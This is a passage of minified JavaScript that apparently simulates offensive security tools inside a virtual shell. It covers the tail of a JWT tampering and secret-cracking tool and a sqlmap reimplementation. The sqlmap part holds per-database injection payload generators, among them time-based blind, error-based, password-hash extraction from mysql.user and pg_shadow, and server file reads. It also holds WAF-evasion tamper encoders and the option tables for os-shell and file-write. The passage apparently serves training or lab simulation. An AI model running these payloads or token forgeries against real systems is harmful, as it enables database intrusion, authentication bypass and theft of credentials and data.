Signature unchanged - no signing method specified (-S or -X)`,"grn"),await c(`${E(G,te)}.${H}`,"Tampered token","Tampered token:"),0}if(t.injectclaims){let d=t.headerclaim??[],T=t.payloadclaim??[],a=t.headervalue??[],r=t.payloadvalue??[];if(!d.length&&!T.length)return o("No claims specified: use -hc or -pc","red"),1;if(d.length!==a.length||T.length!==r.length)return o("Amount of payload/header claims and values does not match: every -pc needs a -pv, every -hc a -hv","red"),1;let l=W=>e.vfs.tryGet(e.abs(W))?.t==="f"&&!/^\/dev\//.test(e.abs(W))?Pe(xe(e,W)??""):null,f=[...a.map((W,le)=>["h",d[le],l(W)]),...r.map((W,le)=>["p",T[le],l(W)])].filter(W=>W[2]),g=(W,le,ve)=>{let k=le.split(".");if(k.length>1&&W[k[0]]&&typeof W[k[0]]=="object"){let ee=structuredClone(W),ie=ee;for(let he of k.slice(0,-1))ie=ie[he]=ie[he]&&typeof ie[he]=="object"?ie[he]:{};return ie[k.at(-1)]=ve,ee}return{...W,[le]:ve}};if(G=x,te=U,d.forEach((W,le)=>{G=g(G,W,Hs(a[le]))}),T.forEach((W,le)=>{te=g(te,W,Hs(r[le]))}),L=!0,f.length){let[W,le,ve]=f[0];for(let k of ve.slice(0,5e3))W==="h"?G=g(G,le,Hs(k)):te=g(te,le,Hs(k)),t.sign?await A(G,te,`Injected ${k} into ${le}`):t.exploit?await j(G,te,t.exploit):await c(`${E(G,te)}.${H}`,`Injected ${k} into ${le}`,`Injected ${k} into ${le}`);return 0}if(!t.exploit&&!t.sign)return await c(`${E(G,te)}.${H}`,"Injected token with unchanged signature","Injected token with unchanged signature"),e.sh.note("jwt.forged",J.at(-1)),0}if(t.exploit){let d=await j(G,te,t.exploit);return J.length&&e.sh.note("jwt.forged",J.at(-1)),d}if(t.sign&&(L||t.sign))return L||K(),await A(G,te),e.sh.note("jwt.forged",J.at(-1)),0;if(t.crack){if(!/^hs(256|384|512)$/i.test(x.alg))return o("Algorithm is not HMAC-SHA - cannot test against passwords, try the Verify function.","red"),1;if(t.password!==void 0)return o("Password provided, checking if valid...","cyn"),D(t.password)?(ue(t.password),0):(o(`[-] ${t.password} is not the correct key`,"red"),1);if(t.keyfile){let d=xe(e,t.keyfile);return d===null&&S(`[Errno 2] No such file or directory: '${t.keyfile}'`),D(d)?(o("[+] File loaded: "+t.keyfile+`
[+] This file is the CORRECT key!`,"grn"),0):(o("[-] This key does not match the signature","red"),1)}if(t.dict){let d=t.dict==="jwt-common.txt"&&!e.vfs.exists(e.abs(t.dict))?xe(e,h("jwt-common.txt")):xe(e,t.dict);return d===null&&S(`[Errno 2] No such file or directory: '${t.dict}'`),await re(Pe(d))?0:1}return o(`No cracking option supplied:
Please specify a password/dictionary/Public Key
`,"red"),1}if(t.verify){if(!/^(rs|es|ps)\d{3}$/i.test(x.alg))return o("Algorithm not supported for verification","red"),1;let d={rs:"RSA",es:"EC",ps:"RSA-PSS"}[x.alg.slice(0,2).toLowerCase()],T=a=>{let r=ba(x.alg,a,Y,H);return o(`${d} Signature is ${r?"VALID":"INVALID"}`,r?"grn":"red"),r};if(t.pubkey)return T(v(t.pubkey,!1))?0:1;if(t.jwksfile){let a=xe(e,t.jwksfile);a===null&&S(`[Errno 2] No such file or directory: '${t.jwksfile}'`);let r;try{r=JSON.parse(a)}catch{S("The JWKS is not valid JSON")}let l=r.keys??[r];o("JWKS Contents:","cyn"),o(`Number of keys: ${l.length}
--------`);let f=!1;return l.forEach((g,z)=>{o(`Key ${z+1}
kid: ${g.kid??"(none)"}
kty: ${g.kty}
alg: ${g.alg??"(none)"}`,"cyn");let W=null;try{W=g.kty==="RSA"?{type:"rsa",n:gs(Vt(g.n)),e:gs(Vt(g.e))}:g.kty==="EC"?{type:"ec",curve:Sn(g.crv),Q:[gs(Vt(g.x)),gs(Vt(g.y))]}:null}catch{W=null}if(!W){o("Key type not supported","red");return}let le=`kid_${z}_${Math.floor(e.sh.now()/1e3)}.pem`;Ie(e,le,vn(W)),o(`
Found ${g.kty==="RSA"?"RSA key factors, generating a public key":"ECC key factors, generating a public key"}
[+] ${le}

Attempting to verify token using ${le}`,"cyn"),T(W)&&(f=!0),o("--------")}),f?0:1}return o(`No Public Key or JWKS file provided (-pk/-jw)
`,"red"),1}return K(),m&&(o("[+] Sending token","cyn"),await c(N,"Sending token")),0;function K(){let d=(r,l)=>Object.entries(r).map(([f,g])=>`${l}[+] ${f} = ${g&&typeof g=="object"&&!Array.isArray(g)?`JSON object:
${d(g,l+"    ")}`:typeof g=="string"?`"${g}"`:Array.isArray(g)?JSON.stringify(g):g===null?"null":/^(iat|exp|nbf)$/.test(f)&&typeof g=="number"?`${g}    ==> TIMESTAMP = ${Ze("%Y-%m-%d %H:%M:%S",g*1e3)} (UTC)`:g}`).join(`
`);o(`=====================
Decoded Token Values:
=====================`),o(`
Token header values:`),o(d(x,""),"grn"),o(`
Token payload values:`),o(d(U,""),"grn");let T=e.sh.now()/1e3,a=["iat","exp","nbf"].filter(r=>typeof U[r]=="number");if(a.length){o(`
Seen timestamps:`),o(`[*] ${a[0]} was seen`,"grn");for(let r of a.slice(1)){let l=U[r]-U[a[0]],f=Math.abs(l);o(`[*] ${r} is ${l>=0?"later":"earlier"} than ${a[0]} by: ${Math.floor(f/86400)} days, ${Math.floor(f/3600)%24} hours, ${Math.floor(f/60)%60} mins`,"grn")}typeof U.exp=="number"&&U.exp<T&&o("[-] TOKEN IS EXPIRED!","red")}o(`
----------------------
JWT common timestamps:
iat = IssuedAt
exp = Expires
nbf = NotBefore
----------------------
`),e.sh.note("jwt.read",N)}}var Zr=e=>[...ze(e)].map(t=>t.charCodeAt(0).toString(16).padStart(2,"0")).join(""),ao=(e,t,s)=>`(${[...e].map(n=>`${t}(${n.codePointAt(0)})`).join(s)})`;var We={mysql:{name:"MySQL",errors:/SQL syntax.*?MySQL|You have an error in your SQL syntax|Warning.*?\Wmysqli?_|check the manual that (?:corresponds to|fits) your (?:MySQL|MariaDB) server version|Unknown column '[^ ]+' in|MySqlException|mysqli_sql_exception|SQLSTATE\[\d+\].*?MySQL|XPATH syntax error|com\.mysql\.jdbc/i,probe:["CONNECTION_ID()=CONNECTION_ID()","CONV(10,10,2)=1010"],str:e=>e===""?"''":"0x"+Zr(e),cat:(...e)=>`CONCAT(${e.join(",")})`,wrap:e=>`IFNULL(CAST(${e} AS NCHAR),0x20)`,ord:(e,t)=>`ORD(MID((${e}),${t},1))`,sub:(e,t,s)=>`MID((${e}),${t},${s})`,one:"SELECT ",row:(e,t,s,n)=>`SELECT ${e} FROM ${t}${n?` ORDER BY ${n}`:""} LIMIT ${s},1`,comment:"#",union:"-- -",from:"",id:e=>/^[a-z_]\w*$/i.test(e)?e:`\`${e}\``,table:(e,t)=>`${We.mysql.id(e)}.${We.mysql.id(t)}`,sleep:(e,t,s)=>`(SELECT ${s.int(1e3,9999)} FROM (SELECT(SLEEP(${t}${e?`-(IF(${e},0,${t}))`:""})))${s.str(4,"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ")})`,stack:(e,t)=>e?`SELECT IF((${e}),SLEEP(${t}),1)`:`SELECT SLEEP(${t})`,time:"MySQL >= 5.0.12 AND time-based blind (query SLEEP)",timeOr:"MySQL >= 5.0.12 OR time-based blind (query SLEEP)",stacked:"MySQL >= 5.0.12 stacked queries (comment)",err:[["MySQL >= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)",1,(e,t)=>`EXTRACTVALUE(${t},CONCAT(0x5c,${e}))`,20],["MySQL >= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (UPDATEXML)",3,(e,t)=>`UPDATEXML(${t},CONCAT(0x2e,${e}),${t+1})`,20]],banner:"VERSION()",user:"CURRENT_USER()",db:"DATABASE()",host:"@@HOSTNAME",dba:e=>`(SELECT super_priv FROM mysql.user WHERE user=${We.mysql.str(e.split("@")[0].replace(/'/g,""))} LIMIT 0,1)=0x59`,users:["grantee","INFORMATION_SCHEMA.USER_PRIVILEGES"],pw:["user","authentication_string","mysql.user"],dbs:["schema_name","INFORMATION_SCHEMA.SCHEMATA"],tables:e=>["table_name",`INFORMATION_SCHEMA.TABLES WHERE table_schema=${We.mysql.str(e)}`],columns:(e,t)=>[["column_name","column_type"],`INFORMATION_SCHEMA.COLUMNS WHERE table_name=${We.mysql.str(t)} AND table_schema=${We.mysql.str(e)}`],system:["information_schema","mysql","performance_schema","sys"],file:e=>`LOAD_FILE(${We.mysql.str(e)})`},postgresql:{name:"PostgreSQL",errors:/PostgreSQL.*?ERROR|Warning.*?\Wpg_|valid PostgreSQL result|Npgsql\.|PG::\w*Error|org\.postgresql\.util\.PSQLException|psycopg2?\.errors?\.|ERROR:\s+syntax error at or near|unterminated quoted string at or near|syntax error at or near|invalid input syntax for (?:type|integer)/i,probe:["(SELECT 'a'::text)='a'","QUOTE_IDENT(NULL) IS NULL"],str:e=>e===""?"''":ao(e,"CHR","||"),cat:(...e)=>`${e.join("||")}`,wrap:e=>`COALESCE(${/^\(|^[\w.]+$/.test(e)?e:`(${e})`}::text,(CHR(32)))`,ord:(e,t)=>`ASCII(SUBSTRING((${e})::text FROM ${t} FOR 1))`,sub:(e,t,s)=>`SUBSTRING((${e})::text FROM ${t} FOR ${s})`,row:(e,t,s,n)=>`SELECT ${e} FROM ${t}${n?` ORDER BY ${n}`:""} OFFSET ${s} LIMIT 1`,comment:"--",union:"-- ",from:"",id:e=>/^[a-z_]\w*$/.test(e)&&!/^(user|order|group|table|name)$/.test(e)?e:`"${e}"`,table:(e,t)=>`${We.postgresql.id(e)}.${We.postgresql.id(t)}`,sleep:(e,t,s)=>{let n=s.int(1e3,9999);return e?`${n}=(CASE WHEN (${e}) THEN (SELECT ${n} FROM PG_SLEEP(${t})) ELSE ${n} END)`:`${n}=(SELECT ${n} FROM PG_SLEEP(${t}))`},stack:(e,t)=>e?`SELECT (CASE WHEN (${e}) THEN (SELECT 1 FROM PG_SLEEP(${t})) ELSE 1 END)`:`SELECT PG_SLEEP(${t})`,time:"PostgreSQL > 8.1 AND time-based blind",timeOr:"PostgreSQL > 8.1 OR time-based blind",stacked:"PostgreSQL > 8.1 stacked queries (comment)",err:[["PostgreSQL AND error-based - WHERE or HAVING clause",1,(e,t)=>`${t}=CAST(${e} AS NUMERIC)`,0]],banner:"VERSION()",user:"CURRENT_USER",db:"CURRENT_SCHEMA()",host:null,dba:()=>"(SELECT usesuper=true FROM pg_user WHERE usename=CURRENT_USER OFFSET 0 LIMIT 1)",users:["usename","pg_user"],pw:["usename","passwd","pg_shadow"],dbs:["schemaname","pg_tables"],tables:e=>["tablename",`pg_tables WHERE schemaname=${We.postgresql.str(e)}`],columns:(e,t)=>[["attname","typname"],`pg_attribute b JOIN pg_class a ON a.oid=b.attrelid JOIN pg_type c ON c.oid=b.atttypid JOIN pg_namespace d ON a.relnamespace=d.oid WHERE b.attnum>0 AND a.relname=${We.postgresql.str(t)} AND nspname=${We.postgresql.str(e)}`],system:["information_schema","pg_catalog","pg_toast"],file:e=>`PG_READ_FILE(${We.postgresql.str(e)})`},mssql:{name:"Microsoft SQL Server",errors:/Driver.*? SQL[-_ ]*Server|OLE DB.*? SQL Server|SqlException|Unclosed quotation mark after the character string|Incorrect syntax near|Msg \d+, Level \d+, State \d+|System\.Data\.SqlClient|Microsoft SQL Native Client|Conversion failed when converting/i,probe:["@@SPID=@@SPID","SQUARE(3)=9","LEN(CHAR(65))=1 AND UNICODE(CHAR(65))=65"],str:e=>e===""?"''":ao(e,"CHAR","+"),cat:(...e)=>e.join("+"),wrap:e=>`ISNULL(CAST(${e} AS NVARCHAR(4000)),CHAR(32))`,ord:(e,t)=>`UNICODE(SUBSTRING((${e}),${t},1))`,sub:(e,t,s)=>`SUBSTRING((${e}),${t},${s})`,row:(e,t,s,n)=>{let o=n??e,[u,i]=t.split(/ WHERE (.*)/s);return`SELECT TOP 1 ${e} FROM ${u} WHERE ${i?i+" AND ":""}ISNULL(CAST(${o} AS NVARCHAR(4000)),CHAR(32)) NOT IN (SELECT TOP ${s} ISNULL(CAST(${o} AS NVARCHAR(4000)),CHAR(32)) FROM ${t} ORDER BY ${o}) ORDER BY ${o}`},comment:"--",union:"-- ",from:"",id:e=>/^[a-z_]\w*$/i.test(e)?e:`[${e}]`,table:(e,t)=>`${We.mssql.id(e)}.${t.includes(".")?t.split(".").map(s=>We.mssql.id(s)).join("."):`dbo.${We.mssql.id(t)}`}`,sleep:null,stack:(e,t)=>e?`IF(${e}) WAITFOR DELAY '0:0:${t}'`:`WAITFOR DELAY '0:0:${t}'`,time:"Microsoft SQL Server/Sybase time-based blind (IF)",stacked:"Microsoft SQL Server/Sybase stacked queries (comment)",err:[["Microsoft SQL Server/Sybase AND error-based - WHERE or HAVING clause (IN)",1,(e,t)=>`${t} IN (SELECT (${e}))`,0],["Microsoft SQL Server/Sybase AND error-based - WHERE or HAVING clause (CONVERT)",2,(e,t)=>`${t}=CONVERT(INT,(SELECT ${e}))`,0]],banner:"@@VERSION",user:"SYSTEM_USER",db:"DB_NAME()",host:"@@SERVERNAME",dba:()=>"IS_SRVROLEMEMBER('sysadmin')=1",users:["name","master..syslogins"],pw:["name","master.dbo.fn_varbintohexstr(password_hash)","sys.sql_logins"],dbs:["name","master..sysdatabases"],tables:e=>["table_name",`${e}.INFORMATION_SCHEMA.TABLES`,"table_schema"],columns:(e,t)=>[["column_name","data_type"],`${e}.INFORMATION_SCHEMA.COLUMNS WHERE table_name=${We.mssql.str(t.split(".").at(-1))}`],system:["master","model","msdb","tempdb"]},oracle:{name:"Oracle",errors:/\bORA-\d{4,5}|Oracle error|Oracle.*?Driver|Warning.*?\W(?:oci|ora)_|quoted string not properly terminated|SQL command not properly ended/i,probe:["ROWNUM=ROWNUM","LENGTH(SYSDATE)=LENGTH(SYSDATE)","NVL(NULL,7)=7"],str:e=>e===""?"''":ao(e,"CHR","||"),cat:(...e)=>e.join("||"),wrap:e=>`NVL(CAST(${e} AS VARCHAR(4000)),CHR(32))`,ord:(e,t)=>`ASCII(SUBSTR((${e}),${t},1))`,sub:(e,t,s)=>`SUBSTR((${e}),${t},${s})`,row:(e,t,s,n)=>`SELECT c FROM (SELECT c,ROWNUM AS cap FROM (SELECT ${e} AS c FROM ${t}${n?` ORDER BY ${n}`:""})) WHERE cap=${s+1}`,comment:"--",union:"-- ",from:" FROM DUAL",id:e=>/^[a-z_][\w$#]*$/i.test(e)?e:`"${e}"`,table:(e,t)=>`${We.oracle.id(e)}.${We.oracle.id(t)}`,sleep:(e,t,s)=>{let n=s.int(1e3,9999),o=We.oracle.str(s.str(4,"abcdefghijklmnopqrstuvwxyz"));return e?`${n}=(CASE WHEN (${e}) THEN DBMS_PIPE.RECEIVE_MESSAGE(${o},${t}) ELSE ${n} END)`:`${n}=DBMS_PIPE.RECEIVE_MESSAGE(${o},${t})`},stack:null,time:"Oracle AND time-based blind",timeOr:"Oracle OR time-based blind",err:[["Oracle AND error-based - WHERE or HAVING clause (XMLType)",1,(e,t)=>`${t}=(SELECT UPPER(XMLType(CHR(60)||CHR(58)||${e}||CHR(62))) FROM DUAL)`,0],["Oracle AND error-based - WHERE or HAVING clause (CTXSYS.DRITHSX.SN)",3,(e,t)=>`${t}=CTXSYS.DRITHSX.SN(${t},(${e}))`,0],["Oracle AND error-based - WHERE or HAVING clause (UTL_INADDR.GET_HOST_ADDRESS)",3,(e,t)=>`${t}=UTL_INADDR.GET_HOST_ADDRESS(${e})`,0]],banner:"(SELECT banner FROM v$version WHERE ROWNUM=1)",user:"(SELECT USER FROM DUAL)",db:"(SELECT USER FROM DUAL)",host:null,dba:()=>"(SELECT GRANTED_ROLE FROM DBA_ROLE_PRIVS WHERE GRANTEE=USER AND GRANTED_ROLE=CHR(68)||CHR(66)||CHR(65))=CHR(68)||CHR(66)||CHR(65)",users:["USERNAME","ALL_USERS"],pw:null,dbs:["OWNER","ALL_TABLES"],tables:e=>["TABLE_NAME",`ALL_TABLES WHERE OWNER=${We.oracle.str(e.toUpperCase())}`],columns:(e,t)=>[["COLUMN_NAME","DATA_TYPE"],`ALL_TAB_COLUMNS WHERE TABLE_NAME=${We.oracle.str(t.toUpperCase())} AND OWNER=${We.oracle.str(e.toUpperCase())}`],system:["SYS","SYSTEM","CTXSYS","XDB","MDSYS","OUTLN","DBSNMP","WMSYS"]},sqlite:{name:"SQLite",errors:/SQLite\/JDBCDriver|SQLite\.Exception|Warning.*?\W(?:sqlite_|SQLite3::)|\[?SQLITE_ERROR\]?|SQLite error \d+:|sqlite3\.OperationalError:|SQLite3::SQLException|unrecognized token: "|near "[^"]*": syntax error|org\.sqlite\.JDBC/i,probe:["SQLITE_VERSION()=SQLITE_VERSION()","LAST_INSERT_ROWID()=LAST_INSERT_ROWID()"],str:e=>e===""?"''":`CAST(X'${Zr(e)}' AS TEXT)`,cat:(...e)=>e.join("||"),wrap:e=>`COALESCE(CAST(${e} AS TEXT),CAST(X'20' AS TEXT))`,ord:(e,t)=>`UNICODE(SUBSTR((${e}),${t},1))`,sub:(e,t,s)=>`SUBSTR((${e}),${t},${s})`,row:(e,t,s,n)=>`SELECT ${e} FROM ${t}${n?` ORDER BY ${n}`:""} LIMIT ${s},1`,comment:"--",union:"-- ",from:"",id:e=>/^[a-z_]\w*$/i.test(e)?e:`"${e}"`,table:(e,t)=>We.sqlite.id(t),sleep:(e,t,s)=>{let n=s.int(1e3,9999);return e?`${n}=(CASE WHEN (${e}) THEN (LIKE(CHAR(65,66,67,68,69,70,71),UPPER(HEX(RANDOMBLOB(${t}00000000/2))))) ELSE ${n} END)`:`${n}=LIKE(CHAR(65,66,67,68,69,70,71),UPPER(HEX(RANDOMBLOB(${t}00000000/2))))`},stack:null,time:"SQLite > 2.0 AND time-based blind (heavy query)",heavy:!0,err:[["SQLite >= 3.9 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (JSON path)",2,(e,t)=>`${t}=JSON_EXTRACT(CHAR(123,125),${e})`,0]],banner:"SQLITE_VERSION()",user:null,db:null,host:null,dba:null,users:null,pw:null,dbs:null,tables:()=>["tbl_name","sqlite_master WHERE type=CAST(X'7461626c65' AS TEXT)"],columns:null,system:[]}},sn=e=>{let t=String(e).toLowerCase().replace(/[\s_-]/g,"");return{mysql:"mysql",mariadb:"mysql",postgresql:"postgresql",postgres:"postgresql",pgsql:"postgresql",microsoftsqlserver:"mssql",mssql:"mssql",sqlserver:"mssql",oracle:"oracle",sqlite:"sqlite",sqlite3:"sqlite"}[t]??null},jt=(e,t)=>{let s=e.indexOf(" "),n=/\s$/.test(e)?e.slice(-1):"",o=n?e.slice(0,-1):e;return s<0||s>=o.length?t(o)+n:t(o.slice(0,s+1))+o.slice(s+1).replace(/'(?:[^']|'')*(?:'|$)|"[^"]*(?:"|$)|[^'"]+/g,u=>/^['"]/.test(u)?u:t(u))+n},Ds=/\b(SELECT|UNION|ALL|AND|OR|FROM|WHERE|ORDER|GROUP|BY|LIMIT|OFFSET|NULL|CASE|WHEN|THEN|ELSE|END|CAST|AS|IN|NOT|LIKE|BETWEEN|CONCAT|IFNULL|COALESCE|MID|ORD|ASCII|SUBSTRING|CHAR|CHR|COUNT|DISTINCT|INFORMATION_SCHEMA|TABLES|COLUMNS|SLEEP|HAVING|IS|JOIN|ON|TOP)\b/gi,Yr=e=>{let t="";for(let s=0;s<e.length;s++)if(/^%[0-9a-f]{2}/i.test(e.slice(s)))t+=e.slice(s,s+3),s+=2;else for(let n of ze(e[s]))t+="%"+n.charCodeAt(0).toString(16).toUpperCase().padStart(2,"0");return t},Fs={space2comment:["Replaces space character (' ') with comments '/**/'",e=>jt(e,t=>t.replace(/ /g,"/**/"))],space2plus:["Replaces space character (' ') with plus ('+')",e=>e.replace(/ /g,"+"),!0],space2dash:["Replaces space character (' ') with a dash comment ('--') followed by a random string and a new line ('\\n')",(e,t)=>jt(e,s=>s.replace(/ /g,()=>`--${t.str(6)}
`))],space2hash:["Replaces (MySQL) instances of space character (' ') with a pound character ('#') followed by a random string and a new line ('\\n')",(e,t)=>jt(e,s=>s.replace(/ /g,()=>`#${t.str(6)}
`))],space2randomblank:["Replaces space character (' ') with a random blank character from a valid set of alternate characters",(e,t)=>jt(e,s=>s.replace(/ /g,()=>t.pick(["	",`
`,"\r","\f"])))],space2morecomment:["Replaces space character (' ') with comments '/**_**/'",e=>jt(e,t=>t.replace(/ /g,"/**_**/"))],multiplespaces:["Adds multiple spaces around SQL keywords",e=>jt(e,t=>t.replace(Ds,"  $&  "))],randomcase:["Replaces each keyword character with random case value (e.g. SELECT -> SEleCt)",(e,t)=>jt(e,s=>s.replace(Ds,n=>{let o;do o=[...n].map(u=>t()<.5?u.toLowerCase():u.toUpperCase()).join("");while(n.length>1&&(o===o.toUpperCase()||o===o.toLowerCase()));return o}))],lowercase:["Replaces each keyword character with lower case value",e=>jt(e,t=>t.replace(Ds,s=>s.toLowerCase()))],uppercase:["Replaces each keyword character with upper case value",e=>jt(e,t=>t.replace(Ds,s=>s.toUpperCase()))],randomcomments:["Add random inline comments inside SQL keywords (e.g. SELECT -> S/**/E/**/LECT)",(e,t)=>jt(e,s=>s.replace(Ds,n=>{let o=t.int(1,Math.max(1,n.length-1));return n.length>2?`${n.slice(0,o)}/**/${n.slice(o)}`:n}))],between:["Replaces greater than operator ('>') with 'NOT BETWEEN 0 AND #' and equals operator ('=') with 'BETWEEN # AND #'",e=>{let t=/^(.*\b(?:AND|OR)\b\s+)(?!.*\b(?:AND|OR)\b)([^>]+?)\s*>\s*([^>]+)\s*$/is.exec(e),s=e.replace(/\s*>\s*(\d+|'[^']+'|\w+\(\d+\))/g," NOT BETWEEN 0 AND $1");return s===e&&!t&&(s=e.replace(/\b(\d+)\s*=\s*(\d+)\b/g,"$1 BETWEEN $2 AND $2")),s}],equaltolike:["Replaces all occurrences of operator equal ('=') with 'LIKE' counterpart",e=>jt(e,t=>t.replace(new RegExp("\\s*(?<![<>!:])=\\s*","g")," LIKE "))],symboliclogical:["Replaces AND and OR logical operators with their symbolic counterparts (&& and ||)",e=>jt(e,t=>t.replace(/\bAND\b/gi,"&&").replace(/\bOR\b/gi,"||"))],unionalltounion:["Replaces instances of UNION ALL SELECT with UNION SELECT counterpart",e=>e.replace(/UNION ALL SELECT/gi,"UNION SELECT")],commalesslimit:["Replaces (MySQL) instances like 'LIMIT M, N' with 'LIMIT N OFFSET M' counterpart",e=>e.replace(/LIMIT (\d+),\s*(\d+)/gi,"LIMIT $2 OFFSET $1")],commalessmid:["Replaces (MySQL) instances like 'MID(A, B, C)' with 'MID(A FROM B FOR C)' counterpart",e=>{let t=e.search(/MID\(/i);if(t<0)return e;let s=0,n=[];for(let o=t+3;o<e.length;o++)if(e[o]==="(")s++;else if(e[o]===")"){if(!--s)return n.length===2?`${e.slice(0,n[0])} FROM ${e.slice(n[0]+1,n[1])} FOR ${e.slice(n[1]+1)}`:e}else e[o]===","&&s===1&&n.push(o);return e}],charencode:["URL-encodes all characters in a given payload (not processing already encoded)",Yr,!0],chardoubleencode:["Double URL-encodes all characters in a given payload",e=>Yr(e).replace(/%/g,"%25"),!0],charunicodeencode:["Unicode-URL-encodes all characters in a given payload (e.g. SELECT -> %u0053%u0045...)",e=>[...e].map(t=>"%u"+t.charCodeAt(0).toString(16).toUpperCase().padStart(4,"0")).join(""),!0],charunicodeescape:["Unicode-escapes non-encoded characters in a given payload (e.g. SELECT -> \\u0053\\u0045...)",e=>[...e].map(t=>"\\u"+t.charCodeAt(0).toString(16).toUpperCase().padStart(4,"0")).join("")],percentage:["Adds a percentage sign ('%') infront of each character (e.g. SELECT -> %S%E%L%E%C%T)",e=>e.replace(/[A-Za-z]/g,"%$&"),!0],base64encode:["Base64-encodes all characters in a given payload",e=>btoa(ze(e))],apostrophemask:["Replaces apostrophe character (') with its UTF-8 full width counterpart",e=>e.replace(/'/g,"%EF%BC%87"),!0],apostrophenullencode:["Replaces apostrophe character (') with its illegal double unicode counterpart",e=>e.replace(/'/g,"%00%27"),!0],appendnullbyte:["Appends (Access) NULL byte character (%00) at the end of payload",e=>e+"%00",!0],versionedkeywords:["Encloses each non-function keyword with (MySQL) versioned comment",e=>jt(e,t=>t.replace(/\b(SELECT|UNION|ALL|AND|OR|FROM|WHERE|ORDER BY|LIMIT|NULL|CASE|WHEN|THEN|ELSE|END|AS)\b(?!\()/g,"/*!$1*/"))],versionedmorekeywords:["Encloses each keyword with (MySQL) versioned comment",e=>jt(e,t=>t.replace(Ds,s=>`/*!${s}*/`))],escapequotes:["Slash escape single and double quotes (e.g. ' -> \\')",e=>e.replace(/['"]/g,"\\$&")],unmagicquotes:["Replaces quote character (') with a multi-byte combo %BF%27 together with generic comment at the end",e=>{let t=e.replace(/'/g,"%BF%27");return t===e?e:t.replace(/\s*(AND|OR)[\s(]+'[^']*'\s*=.*$/i,"")+(/-- ?$/.test(t)?"":"-- ")},!0],xforwardedfor:["Append a fake HTTP header 'X-Forwarded-For' (and alike)",e=>e],luanginx:["LUA-Nginx WAFs Bypass (e.g. Cloudflare)",e=>e],sp_password:["Appends (MsSQL) function 'sp_password' to the end of the payload",e=>e+"-- sp_password"],plus2concat:["Replaces plus operator ('+') with (MsSQL) function CONCAT() counterpart",e=>e.replace(/\((CHAR\(\d+\)(?:\+CHAR\(\d+\))+)\)/g,(t,s)=>`CONCAT(${s.split("+").join(",")})`)]};delete Fs.luanginx;var lo="1.10.12#stable",Sa={"h|help":"bool",hh:"bool",version:"bool","v|verbose":"int","u|url":"str","d|direct":"str","l|logfile":"str","m|bulkfile":"str","r|requestfile":"str","g|googledork":"str","A|user-agent":"str","H|header":"many",headers:"str",method:"str",data:"str","param-del":"str",cookie:"str","cookie-del":"str","drop-set-cookie":"bool","random-agent":"bool",mobile:"bool",referer:"str",host:"str","auth-type":"str","auth-cred":"str","ignore-code":"str","ignore-redirects":"bool","ignore-timeouts":"bool","ignore-proxy":"bool",proxy:"str",delay:"float",timeout:"float",retries:"int",randomize:"str","safe-url":"str","csrf-token":"str","csrf-url":"str","force-ssl":"bool",hpp:"bool","o|optimize":"bool",threads:"int","keep-alive":"bool","null-connection":"bool","p|parameter":"str",skip:"str","skip-static":"bool",dbms:"str",os:"str",prefix:"str",suffix:"str",tamper:"many","list-tampers":"bool","no-cast":"bool","no-escape":"bool",level:"int",risk:"int",string:"str","not-string":"str",regexp:"str",code:"int","text-only":"bool",titles:"bool",smart:"bool",technique:"str","time-sec":"int","union-cols":"str","union-char":"str","union-from":"str","second-url":"str","second-order":"str","f|fingerprint":"bool","a|all":"bool","b|banner":"bool","current-user":"bool","current-db":"bool",hostname:"bool","is-dba":"bool",users:"bool",passwords:"bool",privileges:"bool",roles:"bool",dbs:"bool",tables:"bool",columns:"bool",schema:"bool",count:"bool",dump:"bool","dump-all":"bool",search:"bool",comments:"bool",statements:"bool",D:"str",T:"str",C:"str",X:"str",U:"str","exclude-sysdbs":"bool",where:"str",start:"int",stop:"int",first:"int",last:"int","sql-query":"str","sql-shell":"bool","sql-file":"str","file-read":"str","file-write":"str","file-dest":"str","os-cmd":"str","os-shell":"bool","os-pwn":"bool","os-smbrelay":"bool","priv-esc":"bool","reg-read":"bool","s|sessionfile":"str","t|trafficfile":"str",answers:"str",batch:"bool","binary-fields":"str",crawl:"int","crawl-exclude":"str","csv-del":"str","dump-format":"str",eta:"bool","flush-session":"bool",forms:"bool","fresh-queries":"bool",hex:"bool","output-dir":"str","parse-errors":"bool",repair:"bool",scope:"str","test-filter":"str","test-skip":"str","z|mnemonics":"str",alert:"str",beep:"bool","disable-coloring":"bool","no-logging":"bool",offline:"bool",purge:"bool",wizard:"bool",update:"bool",dependencies:"bool",tor:"bool","check-tor":"bool","dns-domain":"str",eval:"str","live-cookies":"str","load-cookies":"str"},va={"os-shell":1,"os-cmd":1,"os-pwn":1,"os-smbrelay":1,"file-write":1,"reg-read":1,"priv-esc":1},xa=["direct","googledork","logfile","tor","check-tor","dns-domain","eval","wizard","load-cookies","live-cookies","privileges","roles","comments","statements"],Ea=e=>`Usage: python3 sqlmap [options]

Options:
  -h, --help            Show basic help message and exit
  -hh                   Show advanced help message and exit
  --version             Show program's version number and exit
  -v VERBOSE            Verbosity level: 0-6 (default 1). 3 shows the payloads

  Target:
    At least one of these options has to be provided to define the target(s)

    -u URL, --url=URL   Target URL (e.g. "https://shop.example/item?id=1")
    -r REQUESTFILE      Load HTTP request from a file
    -m BULKFILE         Scan multiple targets given in a textual file

  Request:
    These options can be used to specify how to connect to the target URL

    --data=DATA         Data string to be sent through POST (e.g. "id=1")
    --cookie=COOKIE     HTTP Cookie header value (e.g. "PHPSESSID=a8d127e..")
    --random-agent      Use randomly selected HTTP User-Agent header value
    --proxy=PROXY       Use a proxy to connect to the target URL
${e?`    --method=METHOD     Force usage of given HTTP method (e.g. PUT)
    -A AGENT            HTTP User-Agent header value
    -H HEADER           Extra header (e.g. "X-Forwarded-For: 127.0.0.1")
    --headers=HEADERS   Extra headers, divided by \\n
    --referer=REFERER   HTTP Referer header value
    --auth-type=TYPE    HTTP authentication type (Basic or Bearer)
    --auth-cred=CRED    HTTP authentication credentials (name:password)
    --ignore-code=CODE  Ignore (problematic) HTTP error code (e.g. 401)
    --ignore-redirects  Ignore redirection attempts
    --drop-set-cookie   Ignore Set-Cookie header from response
    --csrf-token=NAME   Parameter used to hold anti-CSRF token
    --csrf-url=URL      URL address to visit for extraction of anti-CSRF token
    --delay=DELAY       Delay in seconds between each HTTP request
    --timeout=TIMEOUT   Seconds to wait before timeout connection (default 30)
    --force-ssl         Force usage of SSL/HTTPS
`:""}
  Injection:
    These options can be used to specify which parameters to test for

